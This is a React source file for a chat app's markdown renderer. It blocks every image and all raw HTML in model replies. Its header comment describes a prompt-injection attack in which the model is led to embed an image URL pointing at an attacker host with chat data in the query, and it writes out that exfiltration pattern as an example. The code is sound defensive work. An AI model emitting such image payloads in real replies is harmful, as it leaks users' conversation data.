"use client";

import { cn } from "@fuutu/ui";
import { code } from "@streamdown/code";
import type { ComponentProps } from "react";
import { defaultRehypePlugins, Streamdown } from "streamdown";

/*
 * The chat's markdown renderer (Streamdown + Shiki). It is the heaviest
 * part of the chat, so it is only ever loaded lazily (`LazyMarkdown` in
 * message.tsx) — import it nowhere else.
 *
 * Model output is untrusted: a prompt injection can ask the model to embed
 * `![](https://attacker/?d=<chat data>)`, which the browser would fetch on
 * render. So a reply never loads an image:
 * - no raw HTML (Streamdown's `raw` plugin is left out — `<img>`,
 *   `<picture>` and friends stay text);
 * - the sanitizer stays on and `harden` blocks every image
 *   ("[Image blocked: alt]"); links still work, Streamdown asks before
 *   opening an external one;
 * - as a second layer the `img` component never renders an `<img>`, only
 *   the URL as text.
 */

type Pluggable = NonNullable<
	ComponentProps<typeof Streamdown>["rehypePlugins"]
>[number];

const [harden] = defaultRehypePlugins.harden as unknown as [Pluggable, object];

const rehypePlugins: Pluggable[] = [
	defaultRehypePlugins.sanitize as Pluggable,
	defaultRehypePlugins.undoubleClobberPrefix as Pluggable,
	[
		harden,
		{
			allowedImagePrefixes: [],
			allowDataImages: false,
			allowedLinkPrefixes: ["*"],
			allowedProtocols: ["*"],
			defaultOrigin: undefined,
		},
	] as unknown as Pluggable,
];

function BlockedImage({ src, alt }: ComponentProps<"img">) {
	return (
		<span className="break-all text-muted-foreground text-xs">
			[{alt || "image"}: {typeof src === "string" ? src : ""}]
		</span>
	);
}

const plugins = { code };
const components = { img: BlockedImage };

export type ChatMarkdownProps = ComponentProps<typeof Streamdown>;

export default function ChatMarkdown({
	className,
	...props
}: ChatMarkdownProps) {
	return (
		<Streamdown
			{...props}
			className={cn(
				"size-full [&>*:first-child]:mt-0 [&>*:last-child]:mb-0",
				className,
			)}
			// Last, so no caller can switch the image and HTML rules off.
			components={components}
			plugins={plugins}
			rehypePlugins={rehypePlugins}
		/>
	);
}
